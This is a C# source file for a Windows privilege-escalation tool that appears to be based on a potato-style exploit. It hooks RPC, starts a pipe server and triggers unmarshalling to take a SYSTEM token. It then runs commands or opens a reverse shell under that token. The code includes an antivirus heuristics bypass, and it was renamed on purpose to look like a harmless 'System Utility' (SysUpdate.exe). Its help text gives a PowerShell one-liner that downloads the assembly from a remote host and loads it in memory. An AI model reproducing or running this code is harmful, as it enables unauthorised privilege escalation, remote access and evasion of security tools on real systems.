using System;
using System.IO;
using System.Reflection;
using System.Diagnostics;
using System.Security.Principal;
using TokenLib;
using NativeInterop;
using System.Runtime.InteropServices;


public class App
{
    public static void Main(string[] args)
    {

        // Rudimentary AV Heuristics Bypass by calling an Uncommon API
        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocExNuma(IntPtr hprocess, IntPtr lpAddress, uint dwSize, UInt32 flAllocationType, UInt32 flProtect, UInt32 nndPreffered);
        [DllImport("kernel32.dll")]
        static extern IntPtr GetCurrentProcess();

        IntPtr mem = VirtualAllocExNuma(GetCurrentProcess(), IntPtr.Zero, 0x1000, 0x3000, 0x4, 0);
        if (mem == IntPtr.Zero)
        {
            return;
        }


        // Establish variables and assembly name
        TextWriter ConsoleWriter = Console.Out;
        Assembly assembly = Assembly.GetExecutingAssembly();
        AssemblyName assemblyName = assembly.GetName();
        string assemblyString = assemblyName.Name;
        string helpMessage = null;


        // Build Help Message (compact, neutral text -- no distinctive banner art)
        string banner = "System Utility v1.2.6";
        string bannerCore = "System Utility Core v1.2.6";

        string helpBody = @"
.--------------------------------.
| Usage from Disk via the Binary |
'--------------------------------'

[+]  Command Execution : ./SysUpdate.exe <command>
[+]  Reverse Shell     : ./SysUpdate.exe --revshell <ip_addr> <port>


.---------------------------------------.
| Usage from Memory via .NET Reflection |
'---------------------------------------'

[+]  Load Locally      : [System.Reflection.Assembly]::LoadFile(""$PWD/SysUpdate.exe"")
[+]  Load Remotely     : [System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData('http(s)://<ip_addr>/SysUpdate.exe'))
---
[+]  Command Execution : [App]::Main('<command>')
[+]  Reverse Shell     : [App]::Main(@('--revshell','<ip_addr>','<port>'))
";


        // Detect AssemblyName and adjust help message accordingly.
        if (assemblyString == "SysUtilCore")
        {
            helpMessage = bannerCore + Environment.NewLine + helpBody;
        }
        else
        {
            helpMessage = banner + Environment.NewLine + helpBody;
        }


        // General Error Correction
        if (args.Length == 0 || string.IsNullOrEmpty(args[0]))
        {
            ConsoleWriter.WriteLine("[-] No arguments detected.  Use '--help' for usage information.\n");
            return;
        }
        else if (args[0] != "--revshell" && args.Length > 1)
        {
            ConsoleWriter.WriteLine("[-] Unexpected arguments detected.  Use '--help' for usage information.");
            ConsoleWriter.WriteLine(" o  (Hint: you might need to wrap your arguments in quotations)\n");

            return;
        }
        else if (args[0] == "--revshell" && args.Length < 3)
        {
            ConsoleWriter.WriteLine("[-] Reverse shell functionality is missing arguments.  Use '--help' for usage information.");
            ConsoleWriter.WriteLine(" o  (Hint: you need to specify an IP address and port)\n");
            return;
        }


        // Return help message
        else if (args[0] == "--help")
        {
            ConsoleWriter.WriteLine(helpMessage);
            return;
        }


        // Establish input variables.
        string commandLine = args[0];
        string IpAddress = null;
        int Port = 0;


        if (commandLine == "--revshell")
        {
            if (args.Length < 3)
            {
                ConsoleWriter.WriteLine("[-] Reverse shell functionality is missing arguments.  Use '--help' for usage information.");
                ConsoleWriter.WriteLine(" o  (Hint: you need to specify an IP address and port)\n");
                return;
            }

            IpAddress = args[1];
            Port = int.Parse(args[2]);
        }

            
        // Start Esoteric Tomfoolery
        try
        {
            ExtContext ExtContext = new ExtContext(ConsoleWriter, Guid.NewGuid().ToString());
            ExtContext.HookRPC();

            ConsoleWriter.WriteLine("[+] Starting Pipe Server...");
            ExtContext.Start();

            UnmarshalTrigger unmarshalTrigger = new UnmarshalTrigger(ExtContext);

            try
            {
                int hr = unmarshalTrigger.Trigger();
            }
            catch (Exception e)
            {
                ConsoleWriter.WriteLine(e);
            }
            

            // Attempt to execute command in an elevated security context
            WindowsIdentity systemIdentity = ExtContext.GetToken();
            if (systemIdentity != null)
            {
                string ProcessOutput = null;

				TokenUtils.createProcessReadOut(out ProcessOutput, ConsoleWriter, systemIdentity.Token, commandLine, IpAddress, Port);

                // WIP: This isn't working with .NET Reflection; needs troubleshooting.
                //ConsoleWriter.WriteLine($"Exported Process Output: {ProcessOutput}");

                // Store process output in an environment variable that can be interacted with in PowerShell if using Reflection
                if (ProcessOutput != null)
                {
                    Environment.SetEnvironmentVariable("SysOutput", ProcessOutput); // Variable Name: $env:SysOutput
                }
                else
                {
                    Environment.SetEnvironmentVariable("SysOutput", "null"); // Variable Name: $env:SysOutput
                }
            }
            else
            {
                ConsoleWriter.WriteLine("[-] Failed to impersonate security context token.");
            }

            ExtContext.Restore();
            ExtContext.Stop();
        }
        catch (Exception e)
        {
            ConsoleWriter.WriteLine($"[-] Error! Exception: {e.Message}");
        }
    }
}
